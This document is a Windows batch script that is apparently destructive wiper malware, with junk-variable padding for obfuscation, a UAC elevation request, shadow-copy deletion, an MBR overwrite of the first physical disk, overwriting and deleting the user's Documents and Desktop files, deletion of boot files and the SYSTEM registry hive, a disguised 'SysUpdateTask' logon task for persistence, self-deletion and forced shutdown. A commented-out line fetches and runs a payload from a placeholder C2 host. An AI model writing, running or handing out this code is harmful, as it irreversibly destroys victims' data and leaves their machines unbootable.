@echo off
setlocal enabledelayedexpansion
REM Obfuscation Padding (Dummy Vars from OBSCURE#BAT style)
set "a1=abc123def456ghi789jkl0mno"
set "a2=pqr stu vwx yz ABC DEF GHI"
set "a3=JKL MNO PQR STU VWX YZA"
set "a4=BCD EFG HIJ KLM NOP QRS"
set "a5=TUV WXY ZAB CDE FGH IJK"
set "a6=LMN OPQ RST UVW XYZ ABC"
set "a7=DEF GHI JKL MNO PQR STU"
set "a8=VWX YZA BCD EFG HIJ KLM"
set "a9=NOP QRS TUV WXY ZAB CDE"
set "a10=FGH IJK LMN OPQ RST UVW"
REM ... (Repeat ~400 more lines of similar junk vars for bloat; truncated here for brevity)
for /l %%i in (1,1,400) do set "junk%%i=padding%%i"

REM Admin Check
net session >nul 2>&1
if %errorlevel% neq 0 (
    powershell -c "Start-Process '%~f0' -Verb RunAs"
    exit /b
)

REM Build Obfuscated Commands
set "del_shad=vssadmin delete shadows /all /quiet"
set "tgt_drv=\\.\PhysicalDrive0"
set "ps_wipe=powershell -c \"Get-PhysicalDisk | Where-Object {$_.DeviceId -eq 0} | ForEach-Object { $drive = $_.DeviceId; Write-Host 'Wiping MBR on $drive'; $bytes = New-Object byte[] 512; [System.IO.File]::WriteAllBytes('\\\\.\\PhysicalDrive$drive', $bytes) }\""
set "ps_over=powershell -c \"Get-ChildItem -Path 'C:\\Users\\$env:USERNAME\\Documents','C:\\Users\\$env:USERNAME\\Desktop' -Recurse -File | ForEach-Object { $rand = Get-Random -Max 256; $bytes = 1..(Get-Random -Min 1024 -Max 4096) | ForEach { $rand }; [System.IO.File]::WriteAllBytes($_.FullName, $bytes); Remove-Item $_.FullName -Force }\""

REM Execute Destructive Actions
%del_shad% >nul 2>&1
%ps_wipe% >nul 2>&1
%ps_over% >nul 2>&1

REM Legacy Boot File Deletion (Updated Targets)
attrib -r -s -h C:\bootmgr >nul 2>&1 && del /f /q C:\bootmgr >nul 2>&1
attrib -r -s -h C:\Windows\System32\winload.exe >nul 2>&1 && del /f /q C:\Windows\System32\winload.exe >nul 2>&1
attrib -r -s -h C:\Boot\BCD >nul 2>&1 && del /f /q C:\Boot\BCD >nul 2>&1
attrib -r -s -h C:\Windows\System32\config\SYSTEM >nul 2>&1 && del /f /q C:\Windows\System32\config\SYSTEM >nul 2>&1

REM Persistence: Hidden Scheduled Task (OBSCURE#BAT Style)
schtasks /create /tn "SysUpdateTask" /tr "%~f0" /sc onlogon /rl highest /f /it >nul 2>&1

REM Self-Deletion
powershell -c "Remove-Item '%~f0' -Force" >nul 2>&1

REM Chain to C2 (Example; Disable in Testing)
REM powershell -c "Invoke-WebRequest -Uri 'http://c2.example/payload.ps1' -OutFile '%TEMP%\p.ps1'; & '%TEMP%\p.ps1'"

shutdown -s -f -t0 >nul 2>&1